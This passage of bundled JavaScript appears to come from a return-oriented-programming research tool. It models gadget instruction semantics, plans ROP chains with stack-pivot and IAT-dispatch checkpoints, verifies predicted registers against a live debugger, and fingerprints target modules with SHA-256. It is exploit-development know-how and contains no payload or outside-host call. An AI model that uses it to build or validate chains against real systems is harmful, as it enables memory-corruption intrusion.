    let state = initialRegisterTransforms(arch);
    for (const step of instructionSemantics) {
      if (step.registerEffectsUnknown) {
        state = Object.fromEntries(canonicalRegisters(arch).map((register2) => [register2, unknownExpr2()]));
        continue;
      }
      const nextState = __spreadValues({}, state);
      for (const [register2, effect] of Object.entries(step.registerEffects)) {
        nextState[register2] = substituteExpr(effect, state, register2);
      }
      state = nextState;
    }
    return state;
  }
  function balancedEspCapture(instructions, arch = "x86") {
    var _a;
    const sp = arch === "x64" ? "rsp" : "esp";
    for (let start = 0; start < instructions.length; start += 1) {
      const first = instructions[start];
      if (first.mnemonic !== "push" || ((_a = first.operands[0]) == null ? void 0 : _a.trim().toLowerCase()) !== sp) continue;
      for (let index = start + 1; index < instructions.length; index += 1) {
        const current = instructions[index];
        const mnemonic = current.mnemonic.toLowerCase();
        const operands = current.operands.map((operand) => operand.trim().toLowerCase());
        if (mnemonic === "pop" && operands.length === 1 && operands[0] !== sp) return operands[0];
        if (mnemonic === "push" || mnemonic === "pop" || mnemonic === "ret" || operands.some((operand) => operand.includes(sp))) break;
      }
    }
    return void 0;
  }
  function appendField(current, next) {
    return mergeField(current, next);
  }
  function aggregateStackDelta(instructionSemantics) {
    let exactTotal = 0;
    let conservativeTotal = 0;
    let sawExact = true;
    let sawConservative = false;
    let sawUnknown = false;
    const evidence = [];
    for (const step of instructionSemantics) {
      evidence.push(...step.stackDelta.evidence);
      if (step.stackDelta.values.unknown) {
        sawUnknown = true;
        sawExact = false;
        continue;
      }
      if (step.stackDelta.values.conservative.size > 0) {
        sawConservative = true;
        sawExact = false;
        for (const value of step.stackDelta.values.conservative) {
          conservativeTotal += value;
        }
        continue;
      }
      if (step.stackDelta.values.exact.size === 1) {
        exactTotal += [...step.stackDelta.values.exact][0];
        continue;
      }
      if (step.stackDelta.values.exact.size > 1) {
        sawExact = false;
        sawUnknown = true;
      }
    }
    if (sawUnknown) {
      return makeField2([], [], true, evidence);
    }
    if (sawConservative) {
      return makeField2([], [conservativeTotal], false, evidence);
    }
    if (sawExact) {
      return makeField2([exactTotal], [], false, evidence);
    }
    return makeField2([], [], true, evidence);
  }
  function makeSummary() {
    return {
      schemaVersion: SEMANTIC_SCHEMA_VERSION,
      reads: emptyField(),
      writes: emptyField(),
      stackDelta: emptyField(),
      flags: emptyField(),
      memoryReads: emptyField(),
      memoryWrites: emptyField(),
      flowEffects: emptyField(),
      registerTransforms: initialRegisterTransforms()
    };
  }
  function composeSemanticSequence(sequence, arch = "x86") {
    const instructionSemantics = sequence.instructions.map((instruction, index) => analyzeInstruction(instruction, index, arch));
    const summary = makeSummary();
    for (const semantic of instructionSemantics) {
      summary.reads = appendField(summary.reads, semantic.reads);
      summary.writes = appendField(summary.writes, semantic.writes);
      summary.stackDelta = appendField(summary.stackDelta, semantic.stackDelta);
      summary.flags = appendField(summary.flags, semantic.flags);
      summary.memoryReads = appendField(summary.memoryReads, semantic.memoryReads);
      summary.memoryWrites = appendField(summary.memoryWrites, semantic.memoryWrites);
      summary.flowEffects = appendField(summary.flowEffects, semantic.flowEffects);
    }
    summary.stackDelta = aggregateStackDelta(instructionSemantics);
    summary.registerTransforms = aggregateRegisterTransforms(instructionSemantics, arch);
    const capture = balancedEspCapture(sequence.instructions, arch);
    if (capture) summary.registerTransforms[capture] = registerIdentity(arch === "x64" ? "rsp" : "esp");
    return {
      schemaVersion: SEMANTIC_SCHEMA_VERSION,
      instructionSequenceId: sequence.id,
      instructionSequence: sequence,
      instructionSemantics,
      summary
    };
  }
  function canonicalizeSequenceForPolicy(sequence) {
    return canonicalizeInstructionSequence(sequence);
  }

  // src/semantics/live-provider.ts
  function sequenceFromLiveHit(hit) {
    const parts = hit.mnemonic.split(";").map((part) => part.trim()).filter((part) => part.length > 0);
    const instructions = parts.map((part) => parseInstruction(part));
    const canonical = canonicalizeTextSequence(parts.join(" ; "));
    const addressNumber = Number(hit.address);
    return {
      schemaVersion: SEMANTIC_SCHEMA_VERSION,
      id: `live:${hit.address.toString(16)}:${canonical}`,
      source: { kind: "source-adapter", name: "live", format: "windbg-memory", version: "v1" },
      originalText: `0x${hit.address.toString(16)}: ${parts.join(" ; ")} ;`,
      instructions,
      provenance: {
        module: hit.module,
        // The full address survives in id/originalText; the numeric field is exact
        // for realistic user-space addresses (< 2^53).
        virtualAddress: Number.isSafeInteger(addressNumber) ? addressNumber : void 0,
        // Discovered by scanning executable sections, so executability is proven.
        executable: "EXACT",
        writable: "UNKNOWN",
        aslr: "UNKNOWN",
        rebaseable: "UNKNOWN"
      }
    };
  }
  function sequencesFromLiveHits(hits) {
    return [...hits].map(sequenceFromLiveHit);
  }

  // src/rop/proof/predictor.ts
  var DWORD_MODULUS = BigInt(4294967296);
  function pointerAdd(value, delta, pointerSize) {
    return BigInt.asUintN(pointerSize * 8, value + BigInt(delta));
  }
  function addressKey(address) {
    return address.toString(16);
  }
  function gadgetsAt(corpus, address) {
    if (!corpus) return [];
    return corpus.gadgets.filter((gadget) => gadget.locations.some((location) => location.virtualAddress !== void 0 && BigInt(location.virtualAddress) === address));
  }
  function descriptorFromGadget(gadget, address) {
    const location = gadget.locations.find((entry) => entry.virtualAddress !== void 0 && BigInt(entry.virtualAddress) === address);
    return {
      address,
      semantic: gadget.semanticSummary,
      capabilities: gadget.capabilities,
      module: location == null ? void 0 : location.module,
      instructions: gadget.instructions.map((instruction) => instruction.normalizedText || instruction.originalText)
    };
  }
  function descriptorFromLive(address, instructions, pointerSize) {
    const sequence = sequenceFromLiveHit({ address, mnemonic: instructions.join(" ; ") });
    const semantic = composeSemanticSequence(sequence, archForPointerSize(pointerSize));
    return {
      address,
      semantic,
      capabilities: deriveCapabilities(semantic, []),
      instructions: sequence.instructions.map((instruction) => instruction.normalizedText || instruction.originalText)
    };
  }
  function hasExactFlow2(semantic) {
    const flow = semantic.summary.flowEffects.values;
    return !flow.unknown && flow.conservative.size === 0 && flow.exact.size > 0;
  }
  function normalizeChain(input, adapter, pointerSize) {
    if (Array.isArray(input.chain)) {
      return { steps: input.chain.map((step) => __spreadValues({}, step)), live: /* @__PURE__ */ new Map(), incompleteReasons: [] };
    }
    const parsed = parseManualChain(input.chain, pointerSize);
    const live = /* @__PURE__ */ new Map();
    const incompleteReasons = [];
    const steps = parsed.map((step, index) => {
      var _a;
      if (step.value === void 0 && step.valueBig === void 0) return step;
      const address = (_a = step.valueBig) != null ? _a : BigInt(step.value >>> 0);
      const matches = gadgetsAt(input.corpus, address);
      if (matches.length === 1) {
        return { kind: "gadget", address, comment: `manual gadget ${index}` };
      }
      if (matches.length > 1) {
        incompleteReasons.push(`manual word ${index} at 0x${address.toString(16)} is ambiguous in the corpus`);
        return step;
      }
      const disassembly = adapter.disassemble(address, 16);
      if (disassembly.ok && disassembly.value.instructions.length > 0) {
        const descriptor = descriptorFromLive(address, disassembly.value.instructions, pointerSize);
        if (hasExactFlow2(descriptor.semantic)) {
          live.set(addressKey(address), descriptor);
          return { kind: "gadget", address, comment: `manual live gadget ${index}` };
        }
      }
      return step;
    });
    return { steps, live, incompleteReasons };
  }
  function descriptorFor(step, corpus, live) {
    if (step.kind !== "gadget" || step.address === void 0) return void 0;
    const matches = gadgetsAt(corpus, step.address);
    if (matches.length === 1) return descriptorFromGadget(matches[0], step.address);
    return live.get(addressKey(step.address));
  }
  function proofExpression(expr, targetRegister, pointerSize) {
    if (expr.kind === "unknown") return { kind: "unknown", reason: `unknown ${targetRegister} transform` };
    if (expr.kind === "constant") return Number.isSafeInteger(expr.value) ? { kind: "constant", value: BigInt.asUintN(pointerSize * 8, BigInt(expr.value)) } : { kind: "unknown", reason: `${targetRegister} constant exceeds exact numeric precision` };
    if (expr.kind === "memory") {
      return __spreadValues({ kind: "memory-dword", address: proofExpression(expr.address, targetRegister, pointerSize) }, expr.width === void 0 ? {} : { width: expr.width });
    }
    if (expr.offset.kind !== "constant") {
      return { kind: "unknown", reason: `${targetRegister} has a register-dependent offset` };
    }
    if (expr.base === "none") {
      return { kind: "constant", value: pointerAdd(BigInt(0), expr.offset.value, pointerSize) };
    }
    const register2 = expr.base === "self" ? targetRegister : expr.base;
    return expr.offset.value === 0 ? { kind: "register", register: register2, checkpoint: "before" } : { kind: "register-offset", register: register2, checkpoint: "before", offset: expr.offset.value };
  }
  function isIdentityExpression(expression, register2) {
    return expression.kind === "register" && expression.register === register2 && expression.checkpoint === "before";
  }
  function transitionAssertions(semantic, pointerSize) {
    const stack = pointerSize === 8 ? "rsp" : "esp";
    const assertions = [];
    for (const [register2, transform] of Object.entries(semantic.summary.registerTransforms)) {
      const expected = proofExpression(transform, register2, pointerSize);
      if (isIdentityExpression(expected, register2)) continue;
      const exact = expected.kind !== "unknown";
      assertions.push({
        subject: register2.toUpperCase(),
        expected,
        confidence: exact ? "EXACT" : "UNKNOWN",
        evidence: semantic.instructionSemantics.flatMap((entry) => entry.evidence),
        required: register2 === stack || exact
      });
    }
    return assertions.sort((left, right) => {
      if (left.subject === stack.toUpperCase()) return -1;
      if (right.subject === stack.toUpperCase()) return 1;
      return left.subject.localeCompare(right.subject);
    });
  }
  function provenance(...descriptors) {
    return descriptors.map((descriptor) => ({
      address: descriptor.address,
      module: descriptor.module,
      instructions: descriptor.instructions
    }));
  }
  function capability(descriptor, kind) {
    return descriptor.capabilities.find((entry) => entry.kind === kind);
  }
  function combineSemantics(first, second, pointerSize) {
    const sequence = __spreadProps(__spreadValues({}, first.semantic.instructionSequence), {
      id: `${first.semantic.instructionSequence.id}+${second.semantic.instructionSequence.id}`,
      originalText: `${first.semantic.instructionSequence.originalText} ; ${second.semantic.instructionSequence.originalText}`,
      instructions: [
        ...first.semantic.instructionSequence.instructions,
        ...second.semantic.instructionSequence.instructions
      ]
    });
    return composeSemanticSequence(sequence, archForPointerSize(pointerSize));
  }
  function memoryReadTarget(descriptor, register2, pointerSize) {
    const transform = descriptor.semantic.summary.registerTransforms[register2];
    if (!transform || transform.kind !== "memory") return void 0;
    const address = proofExpression(transform.address, register2, pointerSize);
    return address.kind === "unknown" ? void 0 : __spreadValues({
      kind: "memory-dword",
      address
    }, transform.width === void 0 ? {} : { width: transform.width });
  }
  function pivotTarget(descriptor, pointerSize) {
    const flow = descriptor.semantic.summary.flowEffects.values;
    if (flow.unknown || !flow.exact.has("RETURN")) return void 0;
    const stack = pointerSize === 8 ? "rsp" : "esp";
    const espTransform = descriptor.semantic.summary.registerTransforms[stack];
    const finalEsp = proofExpression(espTransform, stack, pointerSize);
    if (finalEsp.kind !== "register" && finalEsp.kind !== "register-offset") return void 0;
    if (finalEsp.register === stack) return void 0;
    const last = descriptor.semantic.instructionSemantics[descriptor.semantic.instructionSemantics.length - 1];
    if (!last || last.stackDelta.values.unknown || last.stackDelta.values.exact.size !== 1) return void 0;
    const returnDelta = [...last.stackDelta.values.exact][0];
    const targetAddress = finalEsp.kind === "register" ? { kind: "register-offset", register: finalEsp.register, checkpoint: "before", offset: -returnDelta } : finalEsp.offset === returnDelta ? { kind: "register", register: finalEsp.register, checkpoint: "before" } : { kind: "register-offset", register: finalEsp.register, checkpoint: "before", offset: finalEsp.offset - returnDelta };
    return {
      target: { kind: "memory-dword", address: targetAddress },
      assertions: transitionAssertions(descriptor.semantic, pointerSize)
    };
  }
  function semanticIncomplete(descriptor) {
    return descriptor.semantic.summary.flowEffects.values.unknown || descriptor.semantic.summary.stackDelta.values.unknown || descriptor.semantic.instructionSemantics.some((entry) => !entry.supported);
  }
  function buildProofPlan(input, adapter) {
    var _a, _b, _c;
    const snapshot = adapter.readRegisters();
    if (input.pointerSize !== void 0 && snapshot.pointerSize !== void 0 && input.pointerSize !== snapshot.pointerSize) {
      throw new Error("Proof input pointer size does not match the debugger target.");
    }
    const pointerSize = (_a = input.pointerSize) != null ? _a : snapshot.pointerSize;
    if (pointerSize === void 0) throw new Error("Proof target pointer size is unavailable.");
    const normalized = normalizeChain(input, adapter, pointerSize);
    const incompleteReasons = [...normalized.incompleteReasons];
    const descriptors = normalized.steps.map((step, stepIndex) => ({ stepIndex, descriptor: descriptorFor(step, input.corpus, normalized.live) })).filter((entry) => entry.descriptor !== void 0);
    const checkpoints = [];
    let incoming = [];
    let targetOverride;
    for (let position = 0; position < descriptors.length; position += 1) {
      const current = descriptors[position];
      const descriptor = current.descriptor;
      checkpoints.push({
        id: checkpoints.length,
        stepIndex: current.stepIndex,
        label: normalized.steps[current.stepIndex].comment,
        target: targetOverride != null ? targetOverride : { kind: "constant", value: descriptor.address },
        assertions: incoming,
        provenance: provenance(descriptor),
        dynamic: targetOverride !== void 0
      });
      targetOverride = void 0;
      incoming = [];
      if (semanticIncomplete(descriptor)) {
        incompleteReasons.push(`gadget at 0x${descriptor.address.toString(16)} has unknown semantics`);
      }
      const next = descriptors[position + 1];
      const memoryRead = (_b = capability(descriptor, "MEMORY_READ")) != null ? _b : capability(descriptor, "LOAD_MEMORY");
      const dispatch = next ? capability(next.descriptor, "DISPATCH_JMP_REGISTER") : void 0;
      if (next && (memoryRead == null ? void 0 : memoryRead.register) && (dispatch == null ? void 0 : dispatch.register) === memoryRead.register) {
        const target = memoryReadTarget(descriptor, memoryRead.register, pointerSize);
        if (!target) {
          incompleteReasons.push(`IAT dispatch at 0x${descriptor.address.toString(16)} has an unresolved memory target`);
          break;
        }
        const combined = combineSemantics(descriptor, next.descriptor, pointerSize);
        checkpoints.push({
          id: checkpoints.length,
          stepIndex: next.stepIndex,
          label: `${(_c = input.api) != null ? _c : "resolved"} API entry`,
          target,
          assertions: transitionAssertions(combined, pointerSize),
          provenance: provenance(descriptor, next.descriptor),
          dynamic: true,
          apiEntry: true
        });
        position += 1;
        continue;
      }
      const pivot = pivotTarget(descriptor, pointerSize);
      if (pivot) {
        if (next) {
          targetOverride = pivot.target;
          incoming = pivot.assertions;
        } else {
          checkpoints.push({
            id: checkpoints.length,
            stepIndex: current.stepIndex,
            label: "pivot target",
            target: pivot.target,
            assertions: pivot.assertions,
            provenance: provenance(descriptor),
            dynamic: true
          });
        }
        continue;
      }
      incoming = transitionAssertions(descriptor.semantic, pointerSize);
    }
    return {
      steps: normalized.steps,
      checkpoints,
      api: input.api,
      pointerSize,
      incompleteReasons
    };
  }

  // src/rop/proof/comparator.ts
  function resolveProofExpression(expression, before, after, adapter, pointerSize) {
    if (before.pointerSize !== void 0 && before.pointerSize !== pointerSize || after.pointerSize !== void 0 && after.pointerSize !== pointerSize) {
      return { ok: false, reason: "proof register width differs from the target" };
    }
    return evaluate(expression, { before, after, adapter, pointerSize });
  }
  function registerValue(snapshot, register2) {
    const normalized = register2.toLowerCase();
    if (normalized === "eip" || normalized === "rip") return snapshot.eip;
    if (normalized === "esp" || normalized === "rsp") return snapshot.esp;
    return snapshot.registers[normalized];
  }
  function wordLittleEndian(bytes) {
    return bytes.reduce((value, byte, index) => value | BigInt(byte) << BigInt(index * 8), BigInt(0));
  }
  function evaluate(expression, context) {
    var _a;
    switch (expression.kind) {
      case "constant":
        return { ok: true, value: BigInt.asUintN(context.pointerSize * 8, expression.value) };
      case "register": {
        const snapshot = expression.checkpoint === "before" ? context.before : context.after;
        const value = registerValue(snapshot, expression.register);
        return value === void 0 ? { ok: false, reason: `register ${expression.register} is unavailable` } : { ok: true, value: BigInt.asUintN(context.pointerSize * 8, value) };
      }
      case "register-offset": {
        const value = registerValue(context.before, expression.register);
        return value === void 0 ? { ok: false, reason: `register ${expression.register} is unavailable` } : { ok: true, value: BigInt.asUintN(context.pointerSize * 8, value + BigInt(expression.offset)) };
      }
      case "memory-dword": {
        const address = evaluate(expression.address, context);
        if (!address.ok) return address;
        const width = (_a = expression.width) != null ? _a : context.pointerSize;
        const bytes = context.adapter.readMemory(address.value, width);
        if (!bytes.ok) return { ok: false, reason: bytes.error.message };
        if (bytes.value.length !== width) {
          return { ok: false, reason: `expected ${width} memory bytes, observed ${bytes.value.length}` };
        }
        return { ok: true, value: wordLittleEndian(bytes.value) };
      }
      case "sum": {
        let value = BigInt(0);
        for (const term of expression.terms) {
          const evaluated = evaluate(term, context);
          if (!evaluated.ok) return evaluated;
          value = BigInt.asUintN(context.pointerSize * 8, value + evaluated.value);
        }
        return { ok: true, value };
      }
      case "deferred":
      case "unknown":
        return { ok: false, reason: expression.reason };
    }
  }
  function formatExpression(expression, pointerSize) {
    var _a;
    switch (expression.kind) {
      case "constant":
        return `0x${BigInt.asUintN(pointerSize * 8, expression.value).toString(16).padStart(pointerSize * 2, "0")}`;
      case "register":
        return `${expression.register.toUpperCase()}@${expression.checkpoint}`;
      case "register-offset":
        return `${expression.register.toUpperCase()}@before${expression.offset >= 0 ? "+" : ""}${expression.offset}`;
      case "memory-dword":
        return `${((_a = expression.width) != null ? _a : pointerSize) === 8 ? "QWORD" : "DWORD"}[${formatExpression(expression.address, pointerSize)}]`;
      case "sum":
        return expression.terms.map((term) => formatExpression(term, pointerSize)).join(" + ");
      case "deferred":
        return `deferred: ${expression.reason}`;
      case "unknown":
        return `unknown: ${expression.reason}`;
    }
  }
  function observedExpression(subject) {
    return { kind: "register", register: subject.toLowerCase(), checkpoint: "after" };
  }
  function signedDifference(observed, expected, pointerSize) {
    return Number(BigInt.asIntN(pointerSize * 8, observed - expected));
  }
  function compareCheckpoint(input, adapter) {
    var _a, _b, _c;
    const current = adapter.readRegisters();
    const pointerSize = (_b = (_a = input.pointerSize) != null ? _a : current.pointerSize) != null ? _b : input.previous.pointerSize;
    if (pointerSize === void 0) throw new Error("Proof target pointer size is unavailable.");
    if (input.previous.pointerSize !== void 0 && input.previous.pointerSize !== pointerSize || current.pointerSize !== void 0 && current.pointerSize !== pointerSize) {
      throw new Error("Proof register width differs from the target.");
    }
    const instructionPointer = pointerSize === 8 ? "RIP" : "EIP";
    const stackPointer3 = pointerSize === 8 ? "RSP" : "ESP";
    const context = { before: input.previous, after: current, adapter, pointerSize };
    const assertions = [];
    const target = input.resolvedTarget === void 0 ? evaluate(input.checkpoint.target, context) : { ok: true, value: BigInt.asUintN(pointerSize * 8, input.resolvedTarget) };
    if (!target.ok) {
      assertions.push({
        subject: instructionPointer,
        expectedExpression: formatExpression(input.checkpoint.target, pointerSize),
        observedValue: current.eip,
        status: "UNVERIFIED",
        confidence: "UNKNOWN",
        evidence: [],
        reason: target.reason
      });
      return {
        checkpointId: input.checkpoint.id,
        timestamp: (/* @__PURE__ */ new Date()).toISOString(),
        outcome: "UNVERIFIED",
        registers: current,
        assertions,
        reason: `Checkpoint target could not be resolved: ${target.reason}`
      };
    }
    const expectedEip = BigInt.asUintN(pointerSize * 8, target.value);
    const observedEip = BigInt.asUintN(pointerSize * 8, current.eip);
    if (expectedEip !== observedEip) {
      assertions.push({
        subject: instructionPointer,
        expectedExpression: formatExpression(input.checkpoint.target, pointerSize),
        expectedValue: expectedEip,
        observedValue: observedEip,
        status: "FAILED",
        confidence: "EXACT",
        evidence: input.checkpoint.provenance.flatMap((entry) => entry.instructions),
        reason: "execution stopped at an unexpected address"
      });
      return {
        checkpointId: input.checkpoint.id,
        timestamp: (/* @__PURE__ */ new Date()).toISOString(),
        outcome: "UNEXPECTED_STOP",
        registers: current,
        assertions,
        reason: `Expected ${instructionPointer} 0x${expectedEip.toString(16)}, observed 0x${observedEip.toString(16)}; checkpoint not advanced.`
      };
    }
    assertions.push({
      subject: instructionPointer,
      expectedExpression: formatExpression(input.checkpoint.target, pointerSize),
      expectedValue: expectedEip,
      observedValue: observedEip,
      status: "VERIFIED",
      confidence: "EXACT",
      evidence: input.checkpoint.provenance.flatMap((entry) => entry.instructions),
      reason: "stop address matched the checkpoint target"
    });
    let unverified = false;
    for (const template of input.checkpoint.assertions) {
      const expected = evaluate(template.expected, context);
      const observed = evaluate((_c = template.observed) != null ? _c : observedExpression(template.subject), context);
      const cannotVerify = template.confidence !== "EXACT" || !expected.ok || !observed.ok;
      if (cannotVerify) {
        const reason = template.confidence !== "EXACT" ? `assertion confidence is ${template.confidence}` : !expected.ok ? expected.reason : !observed.ok ? observed.reason : "assertion is not exact";
        assertions.push({
          subject: template.subject,
          expectedExpression: formatExpression(template.expected, pointerSize),
          expectedValue: expected.ok ? expected.value : void 0,
          observedValue: observed.ok ? observed.value : void 0,
          status: "UNVERIFIED",
          confidence: template.confidence,
          evidence: [...template.evidence],
          reason
        });
        unverified = true;
        continue;
      }
      if (expected.value !== observed.value) {
        const differenceBytes = template.subject.toUpperCase() === stackPointer3 ? signedDifference(observed.value, expected.value, pointerSize) : void 0;
        assertions.push({
          subject: template.subject,
          expectedExpression: formatExpression(template.expected, pointerSize),
          expectedValue: expected.value,
          observedValue: observed.value,
          status: "FAILED",
          confidence: template.confidence,
          evidence: [...template.evidence],
          reason: differenceBytes === void 0 ? "observed value differs from prediction" : `${stackPointer3} differs by ${differenceBytes >= 0 ? "+" : ""}${differenceBytes} bytes`,
          differenceBytes
        });
        return {
          checkpointId: input.checkpoint.id,
          timestamp: (/* @__PURE__ */ new Date()).toISOString(),
          outcome: "FAILED",
          registers: current,
          assertions,
          reason: assertions[assertions.length - 1].reason
        };
      }
      assertions.push({
        subject: template.subject,
        expectedExpression: formatExpression(template.expected, pointerSize),
        expectedValue: expected.value,
        observedValue: observed.value,
        status: "VERIFIED",
        confidence: template.confidence,
        evidence: [...template.evidence],
        reason: "observed value matched the prediction"
      });
    }
    return {
      checkpointId: input.checkpoint.id,
      timestamp: (/* @__PURE__ */ new Date()).toISOString(),
      outcome: unverified ? "UNVERIFIED" : "VERIFIED",
      registers: current,
      assertions,
      reason: unverified ? "Checkpoint reached, but one or more assertions could not be verified." : "Checkpoint and all exact assertions matched."
    };
  }

  // src/rop/proof/fingerprint.ts
  var INITIAL = Uint32Array.from([
    1779033703,
    3144134277,
    1013904242,
    2773480762,
    1359893119,
    2600822924,
    528734635,
    1541459225
  ]);
  var ROUND = Uint32Array.from([
    1116352408,
    1899447441,
    3049323471,
    3921009573,
    961987163,
    1508970993,
    2453635748,
    2870763221,
    3624381080,
    310598401,
    607225278,
    1426881987,
    1925078388,
    2162078206,
    2614888103,
    3248222580,
    3835390401,
    4022224774,
    264347078,
    604807628,
    770255983,
    1249150122,
    1555081692,
    1996064986,
    2554220882,
    2821834349,
    2952996808,
    3210313671,
    3336571891,
    3584528711,
    113926993,
    338241895,
    666307205,
    773529912,
    1294757372,
    1396182291,
    1695183700,
    1986661051,
    2177026350,
    2456956037,
    2730485921,
    2820302411,
    3259730800,
    3345764771,
    3516065817,
    3600352804,
    4094571909,
    275423344,
    430227734,
    506948616,
    659060556,
    883997877,
    958139571,
    1322822218,
    1537002063,
    1747873779,
    1955562222,
    2024104815,
    2227730452,
    2361852424,
    2428436474,
    2756734187,
    3204031479,
    3329325298
  ]);
  function rotateRight(value, bits) {
    return value >>> bits | value << 32 - bits;
  }
  var Sha256 = class {
    constructor() {
      this.state = Uint32Array.from(INITIAL);
      this.pending = [];
      this.length = BigInt(0);
      this.finished = false;
    }
    update(bytes) {
      if (this.finished) throw new Error("SHA-256 digest already finalized.");
      this.length += BigInt(bytes.length);
      for (const byte of bytes) {
        this.pending.push(byte);
        if (this.pending.length === 64) {
          this.compress(Uint8Array.from(this.pending));
          this.pending = [];
        }
      }
      return this;
    }
    digestHex() {
      if (this.finished) throw new Error("SHA-256 digest already finalized.");
      this.finished = true;
      const bitLength = this.length * BigInt(8);
      this.pending.push(128);
      while (this.pending.length % 64 !== 56) this.pending.push(0);
      for (let shift = 56; shift >= 0; shift -= 8) {
        this.pending.push(Number(bitLength >> BigInt(shift) & BigInt(255)));
      }
      for (let offset = 0; offset < this.pending.length; offset += 64) {
        this.compress(Uint8Array.from(this.pending.slice(offset, offset + 64)));
      }
      return Array.from(this.state, (word) => word.toString(16).padStart(8, "0")).join("");
    }
    compress(block) {
      const words2 = new Uint32Array(64);
      for (let index = 0; index < 16; index += 1) {
        const offset = index * 4;
        words2[index] = (block[offset] << 24 | block[offset + 1] << 16 | block[offset + 2] << 8 | block[offset + 3]) >>> 0;
      }
      for (let index = 16; index < 64; index += 1) {
        const left = words2[index - 15];
        const right = words2[index - 2];
        const s0 = rotateRight(left, 7) ^ rotateRight(left, 18) ^ left >>> 3;
        const s1 = rotateRight(right, 17) ^ rotateRight(right, 19) ^ right >>> 10;
        words2[index] = words2[index - 16] + s0 + words2[index - 7] + s1 >>> 0;
      }
      let [a, b, c, d, e, f, g, h] = Array.from(this.state);
      for (let index = 0; index < 64; index += 1) {
        const s1 = rotateRight(e, 6) ^ rotateRight(e, 11) ^ rotateRight(e, 25);
        const choice = e & f ^ ~e & g;
        const temp1 = h + s1 + choice + ROUND[index] + words2[index] >>> 0;
        const s0 = rotateRight(a, 2) ^ rotateRight(a, 13) ^ rotateRight(a, 22);
        const majority = a & b ^ a & c ^ b & c;
        const temp2 = s0 + majority >>> 0;
        h = g;
        g = f;
        f = e;
        e = d + temp1 >>> 0;
        d = c;
        c = b;
        b = a;
        a = temp1 + temp2 >>> 0;
      }
      this.state[0] = this.state[0] + a >>> 0;
      this.state[1] = this.state[1] + b >>> 0;
      this.state[2] = this.state[2] + c >>> 0;
      this.state[3] = this.state[3] + d >>> 0;
      this.state[4] = this.state[4] + e >>> 0;
      this.state[5] = this.state[5] + f >>> 0;
      this.state[6] = this.state[6] + g >>> 0;
      this.state[7] = this.state[7] + h >>> 0;
    }
  };
  function sha256(bytes) {
    return new Sha256().update(bytes).digestHex();
  }
  function captureProofFingerprint(scope, adapter) {
    const captured = adapter.getFingerprint(scope);
    if (captured.ok) return captured.value;
    const registers = adapter.readRegisters();
    return {
      processId: BigInt(0),
      threadId: BigInt(0),
      architecture: "unknown",
      pointerSize: 4,
      targetPath: "",
      complete: false,
      incompleteReasons: [captured.error.message],
      modules: [],
      gadgets: [],
      protections: []
    };
  }
  function sameBytes2(left, right) {
    return left.length === right.length && left.every((byte, index) => byte === right[index]);
  }
  function gadgetBytesMatch(address, baseline, current, ownedBreakpoint) {
    if (sameBytes2(baseline, current)) return true;
    if (!ownedBreakpoint || ownedBreakpoint.address !== address || !ownedBreakpoint.enabled) return false;
    if (baseline.length !== current.length || baseline.length === 0 || current[0] !== 204) return false;
    return baseline.slice(1).every((byte, index) => byte === current[index + 1]);
  }
  function compareProofFingerprint(baseline, current, options = {}) {
    const fileHashes = Boolean(baseline.targetSha256 && current.targetSha256);
    const headerHashes = Boolean(baseline.targetHeaderSha256 && current.targetHeaderSha256);
    if (!baseline.complete || !current.complete || !fileHashes && !headerHashes) {
      const reasons2 = [...baseline.incompleteReasons, ...current.incompleteReasons];
      if (!fileHashes && !headerHashes) reasons2.push("target SHA-256 is incomplete");
      return { status: "INCOMPLETE", reasons: [...new Set(reasons2)] };
    }
    const reasons = [];
    if (baseline.processId !== current.processId) reasons.push("process identity changed");
    if (baseline.threadId !== current.threadId) reasons.push("thread identity changed");
    if (baseline.architecture !== current.architecture || baseline.pointerSize !== current.pointerSize) {
      reasons.push("target architecture changed");
    }
    if (baseline.targetPath !== current.targetPath) reasons.push("target path changed");
    if (fileHashes && baseline.targetSha256 !== current.targetSha256) reasons.push("target SHA-256 changed");
    if (headerHashes && baseline.targetHeaderSha256 !== current.targetHeaderSha256) reasons.push("target loaded headers changed");
    for (const expected of baseline.modules) {
      const observed = current.modules.find((module) => module.name === expected.name && module.path === expected.path);
      if (!observed) {
        reasons.push(`module ${expected.name} is no longer loaded`);
        continue;
      }
      if (observed.base !== expected.base || observed.size !== expected.size) {
        reasons.push(`module ${expected.name} mapping changed`);
      }
    }
    for (const expected of baseline.gadgets) {
      const observed = current.gadgets.find((entry) => entry.address === expected.address);
      if (!observed) {
        reasons.push(`gadget 0x${expected.address.toString(16)} is unavailable`);
        continue;
      }
      if (observed.module !== expected.module || observed.rva !== expected.rva || !gadgetBytesMatch(expected.address, expected.bytes, observed.bytes, options.ownedBreakpoint)) {
        reasons.push(`gadget 0x${expected.address.toString(16)} changed`);
      }
    }
    for (const expected of baseline.protections) {
      const observed = current.protections.find((entry) => entry.address === expected.address);
      if (!observed || observed.region.base !== expected.region.base || observed.region.size !== expected.region.size || observed.region.protect !== expected.region.protect) {
        reasons.push(`protection at 0x${expected.address.toString(16)} changed`);
      }
    }
    return reasons.length > 0 ? { status: "STALE_TARGET", reasons } : { status: "CURRENT", reasons: [] };
  }

  // src/rop/proof/store.ts
  function hexWord2(value, pointerSize) {
    return value === void 0 ? void 0 : `0x${BigInt.asUintN(pointerSize * 8, value).toString(16).padStart(pointerSize * 2, "0")}`;
  }
  function jsonSafe(value, pointerSize) {
    if (typeof value === "bigint") return hexWord2(value, pointerSize);
    if (Array.isArray(value)) return value.map((entry) => jsonSafe(entry, pointerSize));
    if (value && typeof value === "object") {
      return Object.fromEntries(Object.entries(value).map(([key2, entry]) => [key2, jsonSafe(entry, pointerSize)]));
    }
    return value;
  }
  function serializeProofRecord(session) {
    const pointerSize = session.baselineFingerprint.pointerSize;
    return {
      schemaVersion: PROOF_RECORD_SCHEMA_VERSION,
      sessionId: session.id,
      mode: session.mode,
      state: session.state,
      executionStatus: session.executionStatus,
      objectiveStatus: session.objectiveStatus,
      objectiveReason: session.objectiveReason,
      targetPath: session.baselineFingerprint.targetPath,
      targetSha256: session.baselineFingerprint.targetSha256,
      targetHeaderSha256: session.baselineFingerprint.targetHeaderSha256,
      observations: session.observations.map((observation2) => ({
        checkpointId: observation2.checkpointId,
        timestamp: observation2.timestamp,
        outcome: observation2.outcome,
        reason: observation2.reason,
        assertions: observation2.assertions.map((assertion) => ({
          subject: assertion.subject,
          expectedExpression: assertion.expectedExpression,
          expectedValue: hexWord2(assertion.expectedValue, pointerSize),
          observedValue: hexWord2(assertion.observedValue, pointerSize),
          status: assertion.status,
          reason: assertion.reason,
          differenceBytes: assertion.differenceBytes
        }))
      })),
